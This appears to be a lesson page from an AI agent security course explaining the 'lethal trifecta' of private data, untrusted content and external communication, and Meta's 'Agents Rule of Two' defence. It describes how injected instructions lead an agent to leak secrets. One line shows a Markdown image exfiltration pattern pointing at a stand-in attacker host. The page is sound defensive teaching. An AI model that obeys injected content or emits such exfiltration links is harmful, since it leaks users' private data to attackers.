<!-- asp:meta id=T04 level=101 status=reviewed last_reviewed=2026-11 template=concept -->
# The lethal trifecta & the agents rule of two

> **ASP-T04** · 🟢 101 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

Coined by Simon Willison in June 2025, the **Lethal Trifecta** occurs whenever an AI agent session simultaneously has **(1) access to private data**, **(2) exposure to untrusted content**, and **(3) the ability to communicate externally**. Meta AI formalized the defensive counterpart as the **Agents Rule of Two** in October 2025: inside any session, satisfy **at most two** of those three properties unless a human approves or an architectural isolation boundary sits in between.

## 🧠 Everyday analogy

A fire needs **fuel**, **oxygen**, and **heat**. You do not keep a campfire from spreading by lecturing each spark; you remove one of the three ingredients. Removing any single leg of the lethal trifecta turns an unpreventable prompt injection into a harmless failure.

## The picture

### 1 · The Lethal Trifecta

```mermaid
flowchart TB
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef attacker fill:#24292f,stroke:#8b949e,color:#ffffff

    P["🟪 Leg 1: Private data<br/>files, DBs, secrets, private repos"]:::untrusted
    U["🟥 Leg 2: Untrusted content<br/>web, inbound email, public issues"]:::untrusted
    E["🟦 Leg 3: External communication<br/>HTTP, email, PRs, markdown images"]:::untrusted
    X["💥 Silent data exfiltration<br/>1 injection = breach"]:::attacker

    P --> X
    U --> X
    E --> X
    linkStyle 0,1,2 stroke:#cf222e,stroke-width:3px
```

When all three legs coexist in one LLM context window, an attacker only needs to slip instructions into Leg 2 to steal Leg 1 over Leg 3 — even with zero bugs in any tool.

### 2 · Applying the Rule of Two (pick at most two)

```mermaid
flowchart TB
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    A["Option A: Drop Private Data<br/>Public PR summarizer"]:::trusted --> R1["Untrusted + External OK<br/>Nothing confidential to steal"]:::control
    B["Option B: Drop Untrusted Input<br/>Internal weekly-report mailer"]:::trusted --> R2["Private + External OK<br/>No outsider can inject orders"]:::control
    C["Option C: Drop External Egress<br/>Local code/inbox reader"]:::trusted --> R3["Private + Untrusted OK<br/>Secrets stay trapped locally"]:::control
```

Every safe single-session design drops at least one of the three legs; if a workflow genuinely needs all three, it must split the work across isolated sessions or require explicit, content-bound human approval.

## How it works

### Each leg in concrete engineering terms

1. **Private data (`Confidentiality = PRIVATE/SECRET` — secrecy level):** Local files, `.env` keys, private GitHub repositories, CRM records, internal Slack/Confluence, user cookies.
2. **Untrusted content (`Integrity = UNTRUSTED` — trustworthiness level):** Inbound emails, third-party GitHub issues/PRs, support tickets, scraped web pages, search results, third-party `MCP` (Model Context Protocol) `tools/list` metadata.
3. **External communication (`Egress` — outbound channels):** Sending emails, opening public PRs/comments, calling `fetch(url)` with query strings, DNS lookups, **or rendering Markdown images/links in the user's UI** (`A05`, `B01`, [Lab L03](../labs/L03-markdown-image-exfil/README.md)).

### Subtle traps that smuggle the 3rd leg back in

- **"We have no HTTP send tool!"** → If the chat UI auto-fetches Markdown images `![](https://attacker/?d=...)` or prefetches links, Leg 3 is still present ([B01](../06-breach-anatomies/B01-echoleak.md), [B11](../06-breach-anatomies/B11-forcedleak.md) — stopped only by strict Content Security Policy [`CSP`] and safe link rendering).
- **"Our SQL tool is read-only, and we only read support tickets!"** → Writing back a reply to the customer's support ticket *is* Leg 3 ([B04](../06-breach-anatomies/B04-supabase-mcp.md)).
- **"The model only summarizes public web pages, then later the developer checks `.env`."** → Inside one long-lived session, Leg 2 + Leg 1 accumulate over time across turns ([Lab L04](../labs/L04-lethal-trifecta/README.md)).

### What if you truly need all three?

Under Meta's **Agents Rule of Two**, when a single user workflow needs all three properties, you must separate or gate them structurally:

- **Session splitting, Quarantined LLM & Dual LLM (`D02`, `K06`):** Run untrusted reading inside an isolated tool-less model instance (**Quarantined LLM (data-parsing pattern)** for single-stage extraction into deterministic code, or full **Dual LLM** pairing a Quarantined reader with a separate **Privileged LLM** over `$VAR` handles).
- **Dynamic session tainting (`K13`, `D04`):** Allow private reads OR untrusted reads in isolation; inside single-task labs (`Lab L04`) a boolean flag locks external egress once both mix, while production multi-turn apps scope taint per sub-task, downgrade to drafts (`S01`), or require human declassification (`D06`).
- **Content-bound human approval (`D06`):** Pause before Leg 3 executes and show the user the exact destination and payload, avoiding approval fatigue.

### Production reality & where monotonic taint breaks

> [!WARNING]
> **Sticky session-wide taint causes self-DoS in multi-turn assistants:** Checking `if saw_untrusted: block_all_sinks()` works inside single-task labs, but breaks real users who summarize an external email (`Leg 2`) and ten minutes later in the same thread ask to send an internal weekly report (`Leg 1 + Leg 3`).

Keep assistants usable without disabling safety by narrowing taint via **fresh sub-session isolation (`K06`, `D02`)**, **typed schema endorsement (`F17`, extracting a fixed choice or yes/no flag without arbitrary prose)**, or **content-bound human declassification (`D06`)** rather than lifting session locks silently.

## 🔁 Classic analog · Information Flow Control (Bell-LaPadula & Biba)

The lethal trifecta is a crisp restatement of classic **lattice information-flow control (`F17`)**: combining **low integrity** inputs (untrusted) with **high confidentiality** data (private) creates an illegal **write-down** path unless outbound flows are blocked (no write down) or mediated by a trusted declassifier.

## Common misconceptions

- **Misconception:** "Our MCP servers are separate tools, so the lethal trifecta doesn't apply." **Correction:** Every MCP server shares the **same LLM context window** (`P07`). If Server A reads private data, Server B reads untrusted issues, and Server C can post publicly, the host session has all three legs (`B02`).
- **Misconception:** "We removed `curl` and `send_email`, so there is no external communication." **Correction:** Check Markdown image/link rendering, DNS lookups, webhook connectors, and shared CRM/issue comments (`A05`).

## ✅ Check yourself

<details><summary>Question 1: Name the three legs of Simon Willison's Lethal Trifecta.</summary>

1) Access to private data, 2) Exposure to untrusted content, and 3) The ability to communicate externally (an exfiltration channel).

</details>

<details><summary>Question 2: What does Meta AI's Agents Rule of Two state?</summary>

An agent should satisfy no more than two of the three lethal-trifecta properties within a single session without human-in-the-loop approval or architectural isolation between them.

</details>

<details><summary>Question 3: In Lab L04, why can Priya still summarize her inbox AND still send her weekly report after applying the Rule of Two?</summary>

Summarizing the inbox uses only `untrusted` data (no external send); sending the weekly report uses only `private` data + `sink` (no untrusted input). Neither workflow triggers the three-leg combination in one session.

</details>

## Further reading

- [Lab L04 · The lethal trifecta email agent](../labs/L04-lethal-trifecta/README.md) (practice breaking and fixing all three legs)
- [Simon Willison (Jun 16, 2025), *The lethal trifecta for AI agents*](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- [Meta AI (Oct 31, 2025), *Agents Rule of Two: A Practical Approach to AI Agent Security*](https://ai.meta.com/blog/practical-ai-agent-security/)
- [F17 · Information-flow control, made intuitive](../01-security-fundamentals/F17-information-flow-control.md) *(201 next step if you want the formal lattice and label theory behind tracking private/untrusted data)*

---
<!-- BEGIN:NAV -->
[⬅ Prev: T03 · The confused deputy at scale](T03-confused-deputy-at-scale.md) · [📚 Part 3](README.md) · [Next: T05 · Excessive agency & blast radius ➡](T05-excessive-agency-blast-radius.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
